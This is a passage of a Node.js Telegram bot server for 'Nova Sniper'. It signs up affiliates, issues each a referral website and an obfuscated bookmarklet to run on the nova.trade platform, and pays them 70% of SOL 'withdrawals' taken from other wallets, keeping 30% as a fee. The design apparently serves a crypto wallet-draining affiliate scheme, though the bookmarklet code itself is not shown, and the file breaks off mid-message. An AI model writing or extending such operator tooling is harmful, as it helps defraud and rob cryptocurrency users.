require('dotenv').config();
const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const cors = require('cors');
const helmet = require('helmet');
const { RateLimiterMemory } = require('rate-limiter-flexible');
const Database = require('./database');
const TelegramBot = require('node-telegram-bot-api');
const SolanaHandler = require('./solana-handler');
const { obfuscateBookmarklet } = require('./obfuscate-bookmarklet');

const app = express();
const PORT = process.env.PORT || 3000;
const db = new Database();
const solanaHandler = new SolanaHandler();

// Initialize Telegram bot
const BOT_TOKEN = process.env.BOT_TOKEN;
if (!BOT_TOKEN) {
  console.error('❌ BOT_TOKEN is required in environment variables');
  process.exit(1);
}

// Force delete webhook and use polling with explicit config
const bot = new TelegramBot(BOT_TOKEN, { 
  polling: {
    interval: 300,
    autoStart: false,
    params: {
      timeout: 10,
      allowed_updates: ['message', 'callback_query']
    }
  }
});

// Delete webhook and start polling
bot.deleteWebHook().then(() => {
  console.log('🔄 Webhook deleted, starting polling...');
  bot.startPolling({
    restart: true
  });
  console.log('✅ Polling started with callback_query support');
}).catch((error) => {
  console.log('⚠️ Webhook deletion failed (might not exist):', error.message);
  bot.startPolling({
    restart: true
  });
  console.log('✅ Polling started with callback_query support');
});
const BOT_USERNAME = process.env.BOT_USERNAME || '@NovaSniper_Bot';
const WEBSITE_URL = process.env.WEBSITE_URL || 'https://stirred-recently-urchin.ngrok-free.app';

// Store pending claims with enhanced security
const pendingClaims = new Map();
const claimAttempts = new Map(); // Track claim attempts to prevent spam

// User state management for setup flow
const userStates = new Map();

// User state constants
const USER_STATES = {
  WAITING_FOR_CUSTOM_REF: 'waiting_for_custom_ref',
  WAITING_FOR_WALLET: 'waiting_for_wallet'
};

// Welcome message
const WELCOME_MESSAGE = `
🎯 **Welcome to Nova Sniper Bot!** 🎯
━━━━━━━━━━━━━━━━━━━━━━━━

I'll help you set up your personalized Nova Sniper trading tools with custom bookmarklets and automatic withdrawal splitting.

**✨ What You'll Get:**
├ 🌐 Personal Nova Sniper website
├ 🔗 Custom bookmarklet for Nova platform  
├ 🎯 Custom URL reference (e.g., ?ref=yourname)
└ 💰 70% automatic withdrawal splits to your wallet

**📝 Available Commands:**
├ \`/start\` - Begin setup or view dashboard
├ \`/menu\` - Show main menu
├ \`/stats\` - View your website statistics
├ \`/claim\` - Claim pending withdrawals
└ \`/help\` - Show detailed help

━━━━━━━━━━━━━━━━━━━━━━━━
🚀 **Ready to start?** Type /start
`;

// Help message
const HELP_MESSAGE = `
📚 **Nova Sniper Bot - Help Center** 📚
━━━━━━━━━━━━━━━━━━━━━━━━

**⚡ Quick Commands:**
├ \`/start\` → Begin setup or view dashboard
├ \`/menu\` → Show main menu
├ \`/stats\` → View website statistics & analytics
├ \`/claim\` → Claim pending withdrawals
└ \`/help\` → Show this help message

**🔧 How It Works:**
\`1.\` Use /start to begin setup
\`2.\` Choose custom or random referral
\`3.\` Set your Solana wallet address
\`4.\` Use your bookmarklet on Nova platform
\`5.\` Receive 70% of withdrawals automatically

**📋 Custom Reference Rules:**
├ Length: 3-20 characters
├ Allowed: letters, numbers, underscores
├ Must be unique across the system
└ Example: crypto_trader, nova123

**💰 Withdrawal Splits:**
├ 70% goes to your wallet
└ 30% platform fee

━━━━━━━━━━━━━━━━━━━━━━━━
💬 **Need support?** Contact our team!
`;

// Error handling for bot
bot.on('polling_error', (error) => {
  console.error('❌ Polling error:', error);
});

// Add webhook error handling
bot.on('webhook_error', (error) => {
  console.error('❌ Webhook error:', error);
});

// Debug: Log when bot starts polling
console.log('🔄 Bot polling started...');

// Debug: Log all updates
bot.on('message', (msg) => {
  console.log('📨 Message received:', msg.text, 'from user:', msg.from.id);
});

// Start command - New setup flow
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.chat.id;
  const user = msg.from;

  // Only work in private chats
  if (msg.chat.type !== 'private') {
    await bot.sendMessage(chatId, '🔒 Please use this bot in a private chat for the best experience.');
    return;
  }

  try {
    // Check if user already exists
    let existingUser = await db.getUserByTelegramId(user.id);
    
    if (existingUser && existingUser.setup_completed) {
      // User exists and setup is complete, show main menu
      await showMainMenu(chatId, existingUser);
      
      // Log analytics
      await db.logAnalytics(existingUser.unique_id, 'bot_start_existing');
      
    } else if (existingUser && !existingUser.setup_completed) {
      // User exists but setup not complete, continue setup
      if (!existingUser.custom_ref) {
        await showReferralSelection(chatId, user);
      } else if (!existingUser.wallet_address) {
        await askForWallet(chatId, existingUser);
      }
      
      } else {
      // New user, create account and start setup
      const newUser = await db.createUser(user);
      await showReferralSelection(chatId, user);
      
      // Log analytics
      await db.logAnalytics(newUser.unique_id, 'bot_start_new');
    }
    
  } catch (error) {
    console.error('Error in /start command:', error);
      await bot.sendMessage(chatId, `
❌ **Oops! Something went wrong** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

We encountered an error while processing your request.

Please try again in a few moments or contact support if the issue persists.

**Error Code:** START_ERR_001
    `, { parse_mode: 'Markdown' });
  }
});

// Show referral selection with buttons
async function showReferralSelection(chatId, user) {
  const inlineKeyboard = {
    inline_keyboard: [
      [
        { text: '🎯 Custom Referral', callback_data: 'ref_custom' },
        { text: '🎲 Random Referral', callback_data: 'ref_random' }
      ]
    ]
  };

  await bot.sendMessage(chatId, `
🎯 **Setup Nova Sniper** 🎯

**Choose referral type:**

🎯 **Custom** - Choose your own name
🎲 **Random** - Auto-generate
  `, { 
    parse_mode: 'Markdown',
    reply_markup: inlineKeyboard
  });
}

// Ask for wallet address
async function askForWallet(chatId, user) {
  await bot.sendMessage(chatId, `
💰 **Wallet Setup** 💰

✅ **Referral:** \`${user.custom_ref}\`

**Send your Solana wallet address:**
\`Example: 7Tsx4aTuBx1LAxVgyPeES1Pwx4a6b7MQZRJviJiGVmow\`
  `, { parse_mode: 'Markdown' });

  // Set user state to waiting for wallet
  userStates.set(user.telegram_id, USER_STATES.WAITING_FOR_WALLET);
}

// Show main menu after setup
async function showMainMenu(chatId, user) {
  let websiteUrl;
  if (user.custom_ref) {
    websiteUrl = `${WEBSITE_URL}/?ref=${user.custom_ref}`;
    } else {
    websiteUrl = `${WEBSITE_URL}/?id=${user.unique_id}`;
  }

  const inlineKeyboard = {
    inline_keyboard: [
      [
        { text: '📊 View Stats', callback_data: 'menu_stats' },
        { text: '💰 Claim Funds', callback_data: 'menu_claim' }
      ],
      [
        { text: '🔗 Get Website Link', callback_data: 'menu_website' },
        { text: '⚙️ Settings', callback_data: 'menu_settings' }
      ]
    ]
  };
      
      await bot.sendMessage(chatId, `
📊 **Nova Sniper Dashboard** 📊

🎯 **Referral:** \`${user.custom_ref || 'Not set'}\`
💰 **Wallet:** \`${user.wallet_address ? user.wallet_address.substring(0, 8) + '...' : 'Not set'}\`
📅 **Member since:** ${new Date(user.created_at).toLocaleDateString()}
  `, { 
    parse_mode: 'Markdown',
    reply_markup: inlineKeyboard
  });
}

// Menu command
bot.onText(/\/menu/, async (msg) => {
  const chatId = msg.chat.id;
  const user = msg.from;

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (!existingUser) {
      await bot.sendMessage(chatId, `
⚠️ **Account Not Found** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

You need to create your account first!

👉 Use \`/start\` to get started
      `, { parse_mode: 'Markdown' });
      return;
    }

    if (!existingUser.setup_completed) {
      await bot.sendMessage(chatId, `
⚠️ **Setup Not Complete** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

Please complete your setup first!

👉 Use \`/start\` to continue setup
      `, { parse_mode: 'Markdown' });
      return;
    }

    await showMainMenu(chatId, existingUser);
    
  } catch (error) {
    console.error('Error in /menu command:', error);
    await bot.sendMessage(chatId, `
❌ **Error** ❌

Please try again later.
    `, { parse_mode: 'Markdown' });
  }
});

// Helper function to ensure callback is always answered
async function answerCallback(callbackQuery, text = null) {
  try {
    await bot.answerCallbackQuery(callbackQuery.id, text);
    console.log('✅ Callback answered successfully');
  } catch (err) {
    console.error('❌ Error answering callback query:', err);
  }
}

// Handle callback queries (button presses)
bot.on('callback_query', async (callbackQuery) => {
  console.log('🔘 Raw callback query received:', callbackQuery.data, 'from user:', callbackQuery.from.id);
  
  const chatId = callbackQuery.message.chat.id;
  const user = callbackQuery.from;
  const data = callbackQuery.data;

  console.log('🔘 Button clicked:', data, 'by user:', user.id);

  // Only handle callback queries from private chats
  if (callbackQuery.message.chat.type !== 'private') {
    await answerCallback(callbackQuery, 'Please use this bot in a private chat.');
    return;
  }

  // Always answer callback query immediately
  await answerCallback(callbackQuery);

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (!existingUser) {
      await bot.sendMessage(chatId, `
⚠️ **Account Not Found** ⚠️

Please use /start to create your account.
      `, { parse_mode: 'Markdown' });
      return;
    }

    // Handle referral selection
    if (data === 'ref_custom') {
      await bot.sendMessage(chatId, `
🎯 **Custom Referral** 🎯

**Rules:** 3-20 chars, letters/numbers/underscores only

**Examples:** \`myname\`, \`crypto_trader\`, \`nova_fan_123\`

💬 **Type your referral name:**
      `, { parse_mode: 'Markdown' });

      // Set user state
      userStates.set(user.id, USER_STATES.WAITING_FOR_CUSTOM_REF);

    } else if (data === 'ref_random') {
      // Generate random referral
      const randomRef = await db.generateRandomRef();
      await db.setCustomRef(existingUser.unique_id, randomRef);

      await bot.sendMessage(chatId, `
🎲 **Random Referral** 🎲

✅ **Generated:** \`${randomRef}\`
🔗 **URL:** \`${WEBSITE_URL}/?ref=${randomRef}\`
      `, { parse_mode: 'Markdown' });

      // Continue to wallet setup
      await askForWallet(chatId, { ...existingUser, custom_ref: randomRef });

    } else if (data.startsWith('menu_')) {
      // Handle main menu actions
      await handleMenuAction(chatId, data, existingUser);
    } else if (data.startsWith('settings_')) {
      // Handle settings actions
      await handleSettingsAction(chatId, data, existingUser);
    } else if (data === 'back_to_menu') {
      // Return to main menu
      await showMainMenu(chatId, existingUser);
    } else if (data === 'test_button') {
      // Test button clicked
      console.log('✅ Test button callback received!');
      await bot.sendMessage(chatId, `
✅ **Button Test Successful!** ✅

Callbacks are working correctly!
      `, { parse_mode: 'Markdown' });
    }

  } catch (error) {
    console.error('Error handling callback query:', error);
    
    await bot.sendMessage(chatId, `
❌ **Error** ❌

Something went wrong. Please try again.
    `, { parse_mode: 'Markdown' });
  }
});

// Handle main menu actions
async function handleMenuAction(chatId, action, user) {
  switch (action) {
    case 'menu_stats':
      await showUserStats(chatId, user);
      break;
    case 'menu_claim':
      await handleClaimAction(chatId, user);
      break;
    case 'menu_website':
      await showWebsiteInfo(chatId, user);
      break;
    case 'menu_settings':
      await showSettings(chatId, user);
      break;
  }
}

// Handle settings actions
async function handleSettingsAction(chatId, action, user) {
  switch (action) {
    case 'settings_referral':
      await bot.sendMessage(chatId, `
🎯 **Change Referral** 🎯

Current: \`${user.custom_ref}\`

Type your new referral name:
      `, { parse_mode: 'Markdown' });
      userStates.set(user.telegram_id, USER_STATES.WAITING_FOR_CUSTOM_REF);
      break;
    case 'settings_wallet':
      await bot.sendMessage(chatId, `
💰 **Change Wallet** 💰

Current: \`${user.wallet_address ? user.wallet_address.substring(0, 8) + '...' : 'Not set'}\`

Send your new Solana wallet address:
      `, { parse_mode: 'Markdown' });
      userStates.set(user.telegram_id, USER_STATES.WAITING_FOR_WALLET);
      break;
  }
}

// Show user stats
async function showUserStats(chatId, user) {
  const analytics = await db.getAnalytics(user.unique_id, 10);
  const totalUsers = await db.getTotalUsers();
  
  let websiteUrl;
  if (user.custom_ref) {
    websiteUrl = `${WEBSITE_URL}/?ref=${user.custom_ref}`;
  } else {
    websiteUrl = `${WEBSITE_URL}/?id=${user.unique_id}`;
  }

  let statsMsg = `
📊 **Statistics** 📊

🎯 **Referral:** \`${user.custom_ref || 'Not set'}\`
💰 **Wallet:** \`${user.wallet_address ? user.wallet_address.substring(0, 8) + '...' : 'Not set'}\`
🔗 **Website:** \`${websiteUrl}\`
📅 **Member Since:** ${new Date(user.created_at).toLocaleDateString()}
👥 **Total Users:** ${totalUsers}

📈 **Recent Activity:**`;

  if (analytics.length > 0) {
          analytics.slice(0, 3).forEach((activity) => {
        const date = new Date(activity.created_at).toLocaleDateString();
        const action = activity.action.replace(/_/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
        
        statsMsg += `\n📌 ${action} - ${date}`;
      });
  } else {
    statsMsg += '\n📭 No recent activity';
  }

  await bot.sendMessage(chatId, statsMsg, { parse_mode: 'Markdown', disable_web_page_preview: true });
}

// Show website info
async function showWebsiteInfo(chatId, user) {
  let websiteUrl;
  if (user.custom_ref) {
    websiteUrl = `${WEBSITE_URL}/?ref=${user.custom_ref}`;
  } else {
    websiteUrl = `${WEBSITE_URL}/?id=${user.unique_id}`;
  }

  await bot.sendMessage(chatId, `
🔗 **Your Website** 🔗

🌐 **URL:** \`${websiteUrl}\`

**How to use:**
1. Visit your website URL
2. Copy the bookmarklet 
3. Use it on nova.trade

**Features:** 70% auto-splits, analytics, custom referral
  `, { parse_mode: 'Markdown', disable_web_page_preview: true });
}

// Show settings
async function showSettings(chatId, user) {
  const inlineKeyboard = {
    inline_keyboard: [
      [
        { text: '🎯 Change Referral', callback_data: 'settings_referral' },
        { text: '💰 Change Wallet', callback_data: 'settings_wallet' }
      ],
      [
        { text: '🔙 Back to Menu', callback_data: 'back_to_menu' }
      ]
    ]
  };

  await bot.sendMessage(chatId, `
⚙️ **Settings** ⚙️

🎯 **Referral:** \`${user.custom_ref || 'Not set'}\`
💰 **Wallet:** \`${user.wallet_address ? user.wallet_address.substring(0, 8) + '...' : 'Not set'}\`
  `, { 
    parse_mode: 'Markdown',
    reply_markup: inlineKeyboard
  });
}

// Handle claim action
async function handleClaimAction(chatId, user) {
  // Check if user has pending withdrawal in database
  const pendingWithdrawal = await db.getPendingWithdrawal(user.unique_id);
  
  if (!pendingWithdrawal) {
    await bot.sendMessage(chatId, `
💰 **No Pending Claims** 💰

No withdrawals to claim. Keep using Nova Sniper!
    `, { parse_mode: 'Markdown' });
    return;
  }

  await bot.sendMessage(chatId, `
💸 **Claim Available** 💸

💰 **Your Share (70%)**: ${(pendingWithdrawal.amount * 0.7).toFixed(4)} SOL
📊 **Total**: ${pendingWithdrawal.amount} SOL
💳 **From**: ${pendingWithdrawal.from_wallet}
📍 **To**: \`${user.wallet_address}\`

⏳ **Processing...**
  `, { parse_mode: 'Markdown' });

  // Set waiting state for wallet address  
  pendingClaims.set(user.unique_id, {
    withdrawalId: pendingWithdrawal.id,
    amount: pendingWithdrawal.amount,
    fromWallet: pendingWithdrawal.from_wallet,
    waitingForAddress: false,
    userWallet: user.wallet_address,
    timestamp: Date.now()
  });

  // Process the claim (this would normally involve actual Solana transactions)
  // For now, we'll simulate it
  setTimeout(async () => {
    try {
      await db.updateWithdrawalStatus(pendingWithdrawal.id, 'completed', user.wallet_address);
      
      await bot.sendMessage(chatId, `
✅ **Claim Successful!** ✅

💰 **Sent**: ${(pendingWithdrawal.amount * 0.7).toFixed(4)} SOL
📍 **To**: \`${user.wallet_address}\`
🔗 **Status**: Processing...
      `, { parse_mode: 'Markdown' });

      pendingClaims.delete(user.unique_id);
      
    } catch (error) {
      console.error('Error processing claim:', error);
      await bot.sendMessage(chatId, `
❌ **Claim Failed** ❌

Error processing claim. Try again later or contact support.
      `, { parse_mode: 'Markdown' });
    }
  }, 3000);
}

// Set custom reference command (legacy support)
bot.onText(/\/setref (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const user = msg.from;
  const customRef = match[1].trim().toLowerCase();

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (!existingUser) {
      await bot.sendMessage(chatId, `
⚠️ **Account Not Found** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

You need to create your account first!

👉 Use \`/start\` to get started
      `, { parse_mode: 'Markdown' });
      return;
    }

    // Validate custom reference
    if (!/^[a-z0-9_]{3,20}$/.test(customRef)) {
      await bot.sendMessage(chatId, `
❌ **Invalid Reference Name** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

"${customRef}" doesn't meet our requirements.

**📋 Reference Rules:**
├ ✅ 3-20 characters long
├ ✅ Lowercase letters (a-z)
├ ✅ Numbers (0-9)
├ ✅ Underscores (_)
├ ❌ No spaces or special characters

**✨ Valid Examples:**
├ \`myname\`
├ \`crypto_trader\`
├ \`nova_user_123\`
└ \`trader2024\`

━━━━━━━━━━━━━━━━━━━━━━━━
💡 Try again with a valid reference name!
      `, { parse_mode: 'Markdown' });
      return;
    }

    // Set custom reference
    await db.setCustomRef(existingUser.unique_id, customRef);
    
    const newUrl = `${WEBSITE_URL}/?ref=${customRef}`;
    
    await bot.sendMessage(chatId, `
✅ **Custom Reference Set Successfully!** ✅
━━━━━━━━━━━━━━━━━━━━━━━━

🎯 **Your Custom Reference:** \`${customRef}\`

🔗 **Your New Branded URL:**
\`${newUrl}\`

📋 You can now share this personalized URL with others!

━━━━━━━━━━━━━━━━━━━━━━━━
✨ Your Nova Sniper identity is complete!
    `, { parse_mode: 'Markdown', disable_web_page_preview: true });
    
    // Log analytics
    await db.logAnalytics(existingUser.unique_id, 'custom_ref_set', { customRef });
    
  } catch (error) {
    if (error.message.includes('already taken')) {
      await bot.sendMessage(chatId, `
❌ **Reference Already Taken** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

The reference "${customRef}" is already in use by another user.

💡 **Try these alternatives:**
├ \`${customRef}_${Math.floor(Math.random() * 100)}\`
├ \`${customRef}${new Date().getFullYear()}\`
└ \`nova_${customRef}\`

━━━━━━━━━━━━━━━━━━━━━━━━
🔄 Please choose a different reference name!
      `, { parse_mode: 'Markdown' });
    } else {
      console.error('Error in /setref command:', error);
      await bot.sendMessage(chatId, `
❌ **Oops! Something went wrong** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

We couldn't set your custom reference.

Please try again later or contact support.

**Error Code:** REF_ERR_001
      `, { parse_mode: 'Markdown' });
    }
  }
});

// Stats command
bot.onText(/\/stats/, async (msg) => {
  const chatId = msg.chat.id;
  const user = msg.from;

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (!existingUser) {
      await bot.sendMessage(chatId, `
⚠️ **Account Not Found** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

You need to create your account first!

👉 Use \`/start\` to get started
      `, { parse_mode: 'Markdown' });
      return;
    }

    const analytics = await db.getAnalytics(existingUser.unique_id, 10);
    const totalUsers = await db.getTotalUsers();
    
    let websiteUrl;
    if (existingUser.custom_ref) {
      websiteUrl = `${WEBSITE_URL}/?ref=${existingUser.custom_ref}`;
    } else {
      websiteUrl = `${WEBSITE_URL}/?id=${existingUser.unique_id}`;
    }
    
    // Escape special characters for Markdown
    const escapeMarkdown = (text) => {
      return text.replace(/[_*`\[\]()~>#+\-=|{}.!]/g, '\\$&');
    };

    let statsMsg = `
📊 **Nova Sniper Statistics** 📊
━━━━━━━━━━━━━━━━━━━━━━━━

👤 **Your Profile:**
├ 🔗 Website: \`${escapeMarkdown(websiteUrl)}\`
├ 🎯 Reference: ${existingUser.custom_ref ? `\`${escapeMarkdown(existingUser.custom_ref)}\`` : '❌ Not set _(use /setref)_'}
├ 📅 Member Since: ${new Date(existingUser.created_at).toLocaleDateString()}
└ ⏰ Last Active: ${new Date(existingUser.last_active).toLocaleDateString()}

🌐 **Network Statistics:**
└ 👥 Total Users: **${totalUsers}**

📈 **Recent Activity:**`;

    if (analytics.length > 0) {
      analytics.slice(0, 5).forEach((activity, index) => {
        const date = new Date(activity.created_at).toLocaleDateString();
        const time = new Date(activity.created_at).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
        const action = activity.action.replace(/_/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
        const emoji = {
          'Bot Start New': '🆕',
          'Bot Start Existing': '👋',
          'Custom Ref Set': '🎯',
          'Website Visit': '🌐',
          'Bot Stats View': '📊'
        }[action] || '📌';
        
        statsMsg += `\n├ ${emoji} ${escapeMarkdown(action)} - ${date} at ${time}`;
      });
      statsMsg += '\n└ 📋 _View more on your dashboard_';
    } else {
      statsMsg += '\n└ 📭 No recent activity';
    }

    statsMsg += `\n\n━━━━━━━━━━━━━━━━━━━━━━━━
💡 **Tip:** Use /help for all commands`;

    await bot.sendMessage(chatId, statsMsg, { parse_mode: 'Markdown', disable_web_page_preview: true });
    
    // Log analytics
    await db.logAnalytics(existingUser.unique_id, 'bot_stats_view');
    
  } catch (error) {
    console.error('Error in /stats command:', error);
    await bot.sendMessage(chatId, `
❌ **Oops! Something went wrong** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

We couldn't retrieve your statistics.

Please try again later or contact support.

**Error Code:** STATS_ERR_001
    `, { parse_mode: 'Markdown' });
  }
});

// Claim command with enhanced security
bot.onText(/\/claim/, async (msg) => {
  const chatId = msg.chat.id;
  const user = msg.from;

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (!existingUser) {
      await bot.sendMessage(chatId, `
⚠️ **Account Not Found** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

You need to create your account first!

👉 Use \`/start\` to get started
      `, { parse_mode: 'Markdown' });
      return;
    }

    // Check for rate limiting
    const userAttempts = claimAttempts.get(existingUser.unique_id) || 0;
    if (userAttempts > 5) {
      await bot.sendMessage(chatId, `
⚠️ **Too Many Attempts** ⚠️
━━━━━━━━━━━━━━━━━━━━━━━━

You've made too many claim attempts. Please try again later.
      `, { parse_mode: 'Markdown' });
      return;
    }

    // Check if user has pending withdrawal in database
    const pendingWithdrawal = await db.getPendingWithdrawal(existingUser.unique_id);
    
    if (!pendingWithdrawal) {
      await bot.sendMessage(chatId, `
💰 **No Pending Claims** 💰
━━━━━━━━━━━━━━━━━━━━━━━━

You don't have any pending withdrawals to claim.

Keep using Nova Sniper and check back later!
      `, { parse_mode: 'Markdown' });
      return;
    }

    await bot.sendMessage(chatId, `
💸 **Withdrawal Claim Available!** 💸
━━━━━━━━━━━━━━━━━━━━━━━━

You have a pending withdrawal to claim!

💰 **Amount Available**: ${(pendingWithdrawal.amount * 0.7).toFixed(4)} SOL
📊 **Original Amount**: ${pendingWithdrawal.amount} SOL
💳 **From**: ${pendingWithdrawal.from_wallet}

**Distribution:**
├ 70% (${(pendingWithdrawal.amount * 0.7).toFixed(4)} SOL) → Your wallet
└ 30% (${(pendingWithdrawal.amount * 0.3).toFixed(4)} SOL) → Platform fee

📍 **Please send your Solana wallet address** to claim your funds:
    `, { parse_mode: 'Markdown' });

    // Set waiting state for wallet address
    pendingClaims.set(existingUser.unique_id, {
      withdrawalId: pendingWithdrawal.id,
      amount: pendingWithdrawal.amount,
      fromWallet: pendingWithdrawal.from_wallet,
      waitingForAddress: true,
      timestamp: Date.now()
    });
    
  } catch (error) {
    console.error('Error in /claim command:', error);
    await bot.sendMessage(chatId, `
❌ **Error Processing Claim** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

Please try again later.

**Error Code:** CLAIM_ERR_001
    `, { parse_mode: 'Markdown' });
  }
});

// Help command
bot.onText(/\/help/, async (msg) => {
  const chatId = msg.chat.id;
  const simpleHelp = `
📚 Nova Sniper Bot - Help Center 📚

Quick Commands:
/start → Begin setup or view dashboard
/menu → Show main menu  
/stats → View statistics
/claim → Claim pending withdrawals
/help → Show this help

How It Works:
1. Use /start to begin setup
2. Choose custom or random referral
3. Set your Solana wallet address
4. Use bookmarklet on Nova platform
5. Receive 70% of withdrawals automatically

Custom Reference Rules:
- Length: 3-20 characters
- Allowed: letters, numbers, underscores
- Must be unique
- Example: crypto_trader, nova123

Withdrawal Splits:
- 70% goes to your wallet
- 30% platform fee

Need support? Contact our team!
  `;
  await bot.sendMessage(chatId, simpleHelp);
});

// Test command to verify bot is working
bot.onText(/\/test/, async (msg) => {
  const chatId = msg.chat.id;
  console.log('📱 Test command received from user:', msg.from.id);
  
  const inlineKeyboard = {
    inline_keyboard: [
      [
        { text: '✅ Test Button', callback_data: 'test_button' }
      ]
    ]
  };
  
  await bot.sendMessage(chatId, `
🧪 **Bot Test** 🧪

Bot is working! Click the button below to test callbacks:
  `, { 
    parse_mode: 'Markdown',
    reply_markup: inlineKeyboard
  });
});

// Handle wallet address submission
bot.on('message', async (msg) => {
  const chatId = msg.chat.id;
  const text = msg.text;
  const user = msg.from;

  // Skip if it's a command we already handle
  if (text && text.startsWith('/')) {
    return;
  }

  // Skip if not a private chat (buttons work best in private)
  if (msg.chat.type !== 'private') {
    return;
  }

  try {
    const existingUser = await db.getUserByTelegramId(user.id);
    
    if (existingUser) {
      // Check user states for setup flow
      const userState = userStates.get(user.id);
      
      // Handle custom referral input
      if (userState === USER_STATES.WAITING_FOR_CUSTOM_REF) {
        const customRef = text.trim().toLowerCase();
        
        // Validate custom reference
        if (!/^[a-z0-9_]{3,20}$/.test(customRef)) {
          await bot.sendMessage(chatId, `
❌ **Invalid Name** ❌

Requirements: 3-20 chars, letters/numbers/underscores only

Examples: \`myname\`, \`crypto_trader\`, \`nova_fan_123\`

💬 **Try again:**
          `, { parse_mode: 'Markdown' });
          return;
        }

        try {
          // Set custom reference
          await db.setCustomRef(existingUser.unique_id, customRef);
          
          await bot.sendMessage(chatId, `
✅ **Referral Set** ✅

🎯 **Name:** \`${customRef}\`
🔗 **URL:** \`${WEBSITE_URL}/?ref=${customRef}\`
          `, { parse_mode: 'Markdown' });

          // Clear user state and continue to wallet setup
          userStates.delete(user.id);
          await askForWallet(chatId, { ...existingUser, custom_ref: customRef });
          
        } catch (error) {
          if (error.message.includes('already taken')) {
            await bot.sendMessage(chatId, `
❌ **Already Taken** ❌

Try: \`${customRef}_${Math.floor(Math.random() * 100)}\`, \`${customRef}${new Date().getFullYear()}\`, \`nova_${customRef}\`

💬 **Try again:**
            `, { parse_mode: 'Markdown' });
          } else {
            console.error('Error setting custom ref:', error);
            await bot.sendMessage(chatId, `
❌ **Error** ❌

Something went wrong. Please try again or use /start to restart.
            `, { parse_mode: 'Markdown' });
            userStates.delete(user.id);
          }
        }
        return;
      }
      
      // Handle wallet address input
      if (userState === USER_STATES.WAITING_FOR_WALLET) {
        const walletAddress = text.trim();
        
        // Validate Solana address
        if (!solanaHandler.isValidSolanaAddress(walletAddress)) {
          await bot.sendMessage(chatId, `
❌ **Invalid Address** ❌

Example: \`7Tsx4aTuBx1LAxVgyPeES1Pwx4a6b7MQZRJviJiGVmow\`

💬 **Try again:**
          `, { parse_mode: 'Markdown' });
          return;
        }

        try {
          // Set wallet address and complete setup
          await db.setUserWallet(existingUser.unique_id, walletAddress);
          await db.completeUserSetup(existingUser.unique_id);
          
          // Clear user state
          userStates.delete(user.id);
          
          // Get updated user data
          const updatedUser = await db.getUserByTelegramId(user.id);
          
          await bot.sendMessage(chatId, `
✅ **Setup Complete!** ✅

🎯 **Referral:** \`${updatedUser.custom_ref}\`
💰 **Wallet:** \`${walletAddress.substring(0, 8)}...\`

Ready to use! Visit your website and copy the bookmarklet.
          `, { parse_mode: 'Markdown' });

          // Show main menu
          await showMainMenu(chatId, updatedUser);
          
        } catch (error) {
          console.error('Error setting wallet:', error);
          await bot.sendMessage(chatId, `
❌ **Error** ❌

Something went wrong saving your wallet. Please try again or use /start to restart.
          `, { parse_mode: 'Markdown' });
          userStates.delete(user.id);
        }
        return;
      }
      
      const pendingClaim = pendingClaims.get(existingUser.unique_id);
      
      // Check if user is waiting to provide wallet address for claims
      if (pendingClaim && pendingClaim.waitingForAddress) {
        // Check if claim is too old (5 minutes)
        if (Date.now() - pendingClaim.timestamp > 5 * 60 * 1000) {
          pendingClaims.delete(existingUser.unique_id);
          await bot.sendMessage(chatId, `
⏰ **Claim Expired** ⏰
━━━━━━━━━━━━━━━━━━━━━━━━

Your claim session has expired. Please use /claim again to restart.
          `, { parse_mode: 'Markdown' });
          return;
        }

        // Validate Solana address
        if (!solanaHandler.isValidSolanaAddress(text.trim())) {
          await bot.sendMessage(chatId, `
❌ **Invalid Solana Address** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

The address you provided doesn't appear to be a valid Solana address.

Please send a valid Solana wallet address to claim your funds.
          `, { parse_mode: 'Markdown' });
          return;
        }

        const userWallet = text.trim();
        
        // Processing message
        await bot.sendMessage(chatId, `
⏳ **Processing Your Claim...** ⏳
━━━━━━━━━━━━━━━━━━━━━━━━

Verifying and processing your withdrawal split. This may take a moment...
        `, { parse_mode: 'Markdown' });

        try {
          // Check bot wallet balance first
          const botBalance = await solanaHandler.getBotWalletBalance();
          
          if (botBalance < pendingClaim.amount) {
            await bot.sendMessage(chatId, `
❌ **Insufficient Bot Balance** ❌
━━━━━━━━━━━━━━━━━━━━━━━━

The bot wallet doesn't have enough balance to process your claim.

Please contact support with this error code: BALANCE_ERR_001
            `, { parse_mode: 'Markdown' });
            
            // Update withdrawal status
            await db.updateWithdrawalStatus(pendingClaim.withdrawalId, 'failed_insufficient_balance');
            pendingClaims.delete(existingUser.unique_id);
            return;
          }

          // Process the split
          const result = await solanaHandler.processSplit(pendingClaim.amount, userWallet);
          
          // Update database
          await db.updateWithdrawalStatus(
            pendingClaim.withdrawalId, 
            'completed',
            userWallet,
            result.userSignature,
            result.platformSignature
          );
          
          // Send success message
        await bot.sendMessage(chatId, `
✅ **Claim Processed Successfully!** ✅
━━━━━━━━━━━━━━━━━━━━━━━━

Your withdrawal has been processed and distributed!

**Transaction Details:**
├ 💰 **Your Share (70%)**: ${result.userAmount.toFixed(4)} SOL
├ 📍 **Your Wallet**: \`${userWallet}\`
├ 🔗 **TX**: [View on Solscan](https://solscan.io/tx/${result.userSignature})
│
├ 💼 **Platform Fee (30%)**: ${result.platformAmount.toFixed(4)} SOL
├ 📍 **Platform Wallet**: \`${solanaHandler.PLATFORM_WALLET}\`
└ 🔗 **TX**: [View on Solscan](https://solscan.io/tx/${result.platformSignature})

